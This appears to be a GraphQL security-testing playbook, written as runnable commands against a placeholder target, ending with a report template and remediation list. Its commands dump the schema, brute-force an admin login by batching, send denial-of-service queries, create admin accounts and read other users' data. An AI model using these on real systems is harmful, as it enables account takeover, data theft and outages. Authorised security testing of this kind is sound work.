# Comprehensive GraphQL Security Testing

## Overview
GraphQL APIs present a unique attack surface due to their introspection capabilities, flexible query structure, and single-endpoint architecture. Common vulnerabilities include exposed introspection revealing the full schema, authorization bypass on individual fields and mutations, batching attacks for credential stuffing, nested query denial-of-service, and information disclosure through verbose error messages. This playbook provides a systematic approach to GraphQL security assessment.

## Prerequisites

```bash
# Tools and setup needed
curl --version
python3 --version
pip install requests graphql-core
nuclei -version
# GraphQL-specific tools
pip install graphql-cop
# InQL Burp extension (conceptual — replicated via curl)
# Altair GraphQL Client (optional)
```

---

## Phase 1: Endpoint Discovery & Introspection

```bash
# Discover the GraphQL endpoint
GRAPHQL_PATHS=("/graphql" "/graphiql" "/v1/graphql" "/api/graphql" "/gql" "/query" "/v1/graph" "/graphql/console" "/altair" "/playground")

for path in "${GRAPHQL_PATHS[@]}"; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" -X POST "https://TARGET$path" \
    -H "Content-Type: application/json" \
    -d '{"query":"{__typename}"}')
  if [ "$STATUS" -ne 404 ] && [ "$STATUS" -ne 000 ]; then
    echo "GraphQL endpoint found: $path (HTTP $STATUS)" | tee -a /workspace/output/TARGET_graphql_endpoint.txt
  fi
done

# Full introspection query to dump the entire schema
curl -s -X POST "https://TARGET/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query":"query IntrospectionQuery{__schema{queryType{name}mutationType{name}subscriptionType{name}types{...FullType}directives{name description locations args{...InputValue}}}}fragment FullType on __Type{kind name description fields(includeDeprecated:true){name description args{...InputValue}type{...TypeRef}isDeprecated deprecationReason}inputFields{...InputValue}interfaces{...TypeRef}enumValues(includeDeprecated:true){name description isDeprecated deprecationReason}possibleTypes{...TypeRef}}fragment InputValue on __InputValue{name description type{...TypeRef}defaultValue}fragment TypeRef on __Type{kind name ofType{kind name ofType{kind name ofType{kind name ofType{kind name ofType{kind name ofType{kind name}}}}}}}"
  }' | python3 -m json.tool | tee /workspace/output/TARGET_graphql_schema.json

# Extract type names from introspection
cat /workspace/output/TARGET_graphql_schema.json | python3 -c "
import sys, json
data = json.load(sys.stdin)
types = data.get('data',{}).get('__schema',{}).get('types',[])
for t in types:
    if not t['name'].startswith('__'):
        fields = [f['name'] for f in (t.get('fields') or [])]
        print(f\"{t['kind']} {t['name']}: {', '.join(fields[:10])}\")
" | tee /workspace/output/TARGET_graphql_types.txt

# If introspection is disabled, try alternate methods
# Suggestions/field bruteforce
curl -s -X POST "https://TARGET/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query":"{__type(name:\"User\"){name fields{name type{name}}}}"}' | \
  tee /workspace/output/TARGET_graphql_type_probe.txt

# Try GET-based introspection (some servers only block POST)
curl -s "https://TARGET/graphql?query=%7B__schema%7BqueryType%7Bname%7D%7D%7D" | \
  tee -a /workspace/output/TARGET_graphql_type_probe.txt
```

---

## Phase 2: Schema Analysis & Sensitive Field Discovery

```bash
# Analyze the schema for sensitive types and fields

cat /workspace/output/TARGET_graphql_schema.json | python3 << 'PYEOF' | tee /workspace/output/TARGET_graphql_sensitive.txt
import sys, json

data = json.load(sys.stdin)
types = data.get('data',{}).get('__schema',{}).get('types',[])

sensitive_keywords = ['password', 'secret', 'token', 'key', 'ssn', 'credit',
                      'admin', 'role', 'permission', 'private', 'internal',
                      'hash', 'salt', 'email', 'phone', 'address', 'salary']

print("=== Sensitive Fields Found ===")
for t in types:
    if t['name'].startswith('__'):
        continue
    for field in (t.get('fields') or []):
        fname = field['name'].lower()
        if any(kw in fname for kw in sensitive_keywords):
            print(f"  {t['name']}.{field['name']} -> {field['type']}")

# Look for mutation types that modify sensitive data
mutations = [t for t in types if t['name'] == data.get('data',{}).get('__schema',{}).get('mutationType',{}).get('name')]
if mutations:
    print("\n=== Mutations ===")
    for field in (mutations[0].get('fields') or []):
        print(f"  {field['name']}({', '.join(a['name'] for a in field.get('args',[]))})")
PYEOF

# Query for sensitive data directly
curl -s -X POST "https://TARGET/graphql" \
  -H "Content-Type: application/json" \
  -H "Cookie: session=SESSIONTOKEN" \
  -d '{"query":"{users{id username email role password token}}"}' | \
  python3 -m json.tool | tee /workspace/output/TARGET_graphql_data_leak.txt

# Test field-level authorization — query admin-only fields as regular user
curl -s -X POST "https://TARGET/graphql" \
  -H "Content-Type: application/json" \
  -H "Cookie: session=REGULAR_USER_TOKEN" \
  -d '{"query":"{users{id email role isAdmin internalNotes ssn}}"}' | \
  tee -a /workspace/output/TARGET_graphql_data_leak.txt

# Access other users' data via ID enumeration
for uid in 1 2 3 4 5; do
  curl -s -X POST "https://TARGET/graphql" \
    -H "Content-Type: application/json" \
    -H "Cookie: session=SESSIONTOKEN" \
    -d "{\"query\":\"{user(id:$uid){id username email role}}\"}" | \
    python3 -c "import sys,json; print(json.dumps(json.load(sys.stdin),indent=2))"
done | tee /workspace/output/TARGET_graphql_idor.txt
```

---

## Phase 3: Batching Attacks (Credential Stuffing / Brute Force)

```bash
# GraphQL allows sending multiple queries in a single request
# This can bypass rate limiting that counts HTTP requests

# Batch login attempts — 100 password guesses in a single HTTP request
python3 << 'PYEOF' | tee /workspace/output/TARGET_graphql_batch_attack.txt
import requests
import json

target = "https://TARGET/graphql"
headers = {"Content-Type": "application/json"}

passwords = ["password", "123456", "admin", "letmein", "welcome",
             "monkey", "dragon", "master", "qwerty", "login",
             "password1", "abc123", "111111", "admin123", "iloveyou"]

# Method 1: Array batching (multiple queries in array)
batch = []
for i, pwd in enumerate(passwords):
    batch.append({
        "query": f'mutation {{ login(username:"admin", password:"{pwd}") {{ token }} }}'
    })

r = requests.post(target, json=batch, headers=headers, timeout=30, verify=False)
print(f"Batch response status: {r.status_code}")
try:
    results = r.json()
    for i, result in enumerate(results):
        if result.get('data',{}).get('login',{}).get('token'):
            print(f"[!] VALID PASSWORD FOUND: {passwords[i]}")
        print(f"  Attempt {i}: {json.dumps(result)[:150]}")
except:
    print(f"  Response: {r.text[:500]}")
PYEOF

# Method 2: Aliased queries in a single operation
python3 << 'PYEOF' | tee -a /workspace/output/TARGET_graphql_batch_attack.txt
import requests

target = "https://TARGET/graphql"
headers = {"Content-Type": "application/json"}

passwords = ["password", "123456", "admin", "letmein", "welcome"]

# Build aliased query
aliases = []
for i, pwd in enumerate(passwords):
    aliases.append(f'attempt{i}: login(username:"admin", password:"{pwd}") {{ token }}')

query = "mutation { " + " ".join(aliases) + " }"
r = requests.post(target, json={"query": query}, headers=headers, timeout=30, verify=False)
print(f"Aliased batch status: {r.status_code}")
print(f"Response: {r.text[:1000]}")
PYEOF
```

---

## Phase 4: Nested Query Denial of Service

```bash
# Deeply nested queries can exhaust server resources
# Especially effective on self-referencing types (User -> friends -> User -> friends...)

# Test query depth limits
curl -s -X POST "https://TARGET/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query":"{users{friends{friends{friends{friends{friends{friends{friends{friends{friends{friends{id}}}}}}}}}}}}"}' | \
  tee /workspace/output/TARGET_graphql_dos.txt

# Circular reference amplification
curl -s -X POST "https://TARGET/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query":"{users{posts{author{posts{author{posts{author{posts{author{id name}}}}}}}}}}"}' \
  -w "\nTime: %{time_total}\n" | \
  tee -a /workspace/output/TARGET_graphql_dos.txt

# Width-based DoS — request many fields and records
curl -s -X POST "https://TARGET/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query":"{users(first:10000){id username email role createdAt posts{id title body comments{id body author{id username}}}}}"}' \
  -w "\nTime: %{time_total}\n" | \
  tee -a /workspace/output/TARGET_graphql_dos.txt

# Fragment-based amplification
curl -s -X POST "https://TARGET/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query":"query{users{...A ...B ...C ...D ...E}}fragment A on User{id name posts{id}}fragment B on User{id name posts{id}}fragment C on User{id name posts{id}}fragment D on User{id name posts{id}}fragment E on User{id name posts{id}}"}' \
  -w "\nTime: %{time_total}\n" | \
  tee -a /workspace/output/TARGET_graphql_dos.txt

# Check if cost analysis or depth limiting is in place
echo "[*] Compare response times and error messages to determine:"
echo "    - Max query depth allowed"
echo "    - Query cost/complexity limits"
echo "    - Rate limiting on GraphQL operations"
```

---

## Phase 5: Mutation Abuse & Authorization Bypass

```bash
# Test mutations that should require elevated privileges

# Create admin user via mutation
curl -s -X POST "https://TARGET/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query":"mutation{createUser(input:{username:\"hacker\",email:\"hacker@evil.com\",password:\"test123\",role:\"ADMIN\"}){id username role}}"}' | \
  tee /workspace/output/TARGET_graphql_mutation_abuse.txt

# Modify another user's data (horizontal privilege escalation)
curl -s -X POST "https://TARGET/graphql" \
  -H "Content-Type: application/json" \
  -H "Cookie: session=REGULAR_USER_TOKEN" \
  -d '{"query":"mutation{updateUser(id:1,input:{role:\"ADMIN\",email:\"hacker@evil.com\"}){id username role}}"}' | \
  tee -a /workspace/output/TARGET_graphql_mutation_abuse.txt

# Delete operations without authorization
curl -s -X POST "https://TARGET/graphql" \
  -H "Content-Type: application/json" \
  -H "Cookie: session=REGULAR_USER_TOKEN" \
  -d '{"query":"mutation{deleteUser(id:2){id}}"}' | \
  tee -a /workspace/output/TARGET_graphql_mutation_abuse.txt

# Mass assignment via mutation input
curl -s -X POST "https://TARGET/graphql" \
  -H "Content-Type: application/json" \
  -H "Cookie: session=SESSIONTOKEN" \
  -d '{"query":"mutation{updateProfile(input:{name:\"test\",isAdmin:true,role:\"ADMIN\",verified:true}){id name isAdmin role}}"}' | \
  tee -a /workspace/output/TARGET_graphql_mutation_abuse.txt

# Test subscription-based data leakage (WebSocket)
python3 << 'PYEOF'
import json, ssl, websocket

ws_url = "wss://TARGET/graphql"
ws = websocket.create_connection(ws_url, sslopt={"cert_reqs": ssl.CERT_NONE})

ws.send(json.dumps({"type": "connection_init", "payload": {}}))
print(ws.recv())

ws.send(json.dumps({
    "id": "1",
    "type": "start",
    "payload": {"query": "subscription { userUpdated { id email password } }"}
}))

import time
time.sleep(5)
try:
    print(ws.recv())
except:
    print("[*] No subscription data received")
ws.close()
PYEOF
```

---

## Phase 6: Information Disclosure & Error Exploitation

```bash
# GraphQL often returns verbose error messages with internal details

# Trigger type errors for information leakage
curl -s -X POST "https://TARGET/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query":"{user(id:\"abc\"){id}}"}' | \
  python3 -m json.tool | tee /workspace/output/TARGET_graphql_errors.txt

# Invalid field names to enumerate valid fields
FIELD_GUESSES=("password" "passwordHash" "secret" "apiKey" "token" "refreshToken" "ssn" "creditCard" "internalId" "adminNotes")
for field in "${FIELD_GUESSES[@]}"; do
  RESP=$(curl -s -X POST "https://TARGET/graphql" \
    -H "Content-Type: application/json" \
    -d "{\"query\":\"{users{$field}}\"}")
  if echo "$RESP" | grep -q "Cannot query field"; then
    SUGGESTIONS=$(echo "$RESP" | grep -oP 'Did you mean "[^"]*"' | head -3)
    echo "Field '$field': $SUGGESTIONS" | tee -a /workspace/output/TARGET_graphql_errors.txt
  elif ! echo "$RESP" | grep -q "error"; then
    echo "Field '$field': ACCESSIBLE!" | tee -a /workspace/output/TARGET_graphql_errors.txt
  fi
done

# Stack trace disclosure
curl -s -X POST "https://TARGET/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query":"{ __nonexistent }"}' | \
  grep -i "stack\|trace\|at \|line\|file\|path" | \
  tee -a /workspace/output/TARGET_graphql_errors.txt

# Debug/development mode indicators
curl -s -X POST "https://TARGET/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query":"{__schema{description}}"}' | \
  tee -a /workspace/output/TARGET_graphql_errors.txt

# GraphQL Cop automated scan
graphql-cop -t "https://TARGET/graphql" 2>/dev/null | \
  tee /workspace/output/TARGET_graphql_cop.txt

# Nuclei GraphQL templates
nuclei -u "https://TARGET/graphql" \
  -tags graphql \
  -o /workspace/output/TARGET_nuclei_graphql.txt
```

---

## Report Template

```
Target: TARGET
Assessment Date: <DATE>
Vulnerability: GraphQL Security Issues
Severity: <Critical/High/Medium depending on findings>
GraphQL Endpoint: <URL>
Findings:
  1. Introspection Enabled: <Yes/No>
  2. Authentication Bypass: <details>
  3. Authorization Bypass: <field-level details>
  4. Batching Allowed: <Yes/No — credential stuffing risk>
  5. Query Depth Limit: <None / N levels>
  6. Sensitive Data Exposed: <fields>
Evidence:
  - /workspace/output/TARGET_graphql_schema.json (full schema dump)
  - /workspace/output/TARGET_graphql_data_leak.txt (sensitive field access)
  - /workspace/output/TARGET_graphql_batch_attack.txt (batching abuse)
  - /workspace/output/TARGET_graphql_dos.txt (DoS via nested queries)
  - /workspace/output/TARGET_graphql_mutation_abuse.txt (unauthorized mutations)
Remediation:
  - Disable introspection in production environments
  - Implement field-level authorization checks (not just type-level)
  - Set query depth limits (recommend max depth of 7-10)
  - Implement query cost analysis to prevent expensive operations
  - Rate-limit by operation count, not just HTTP requests
  - Disable batching or limit batch size
  - Sanitize error messages to prevent information leakage
  - Use persisted queries to restrict allowed operations
```
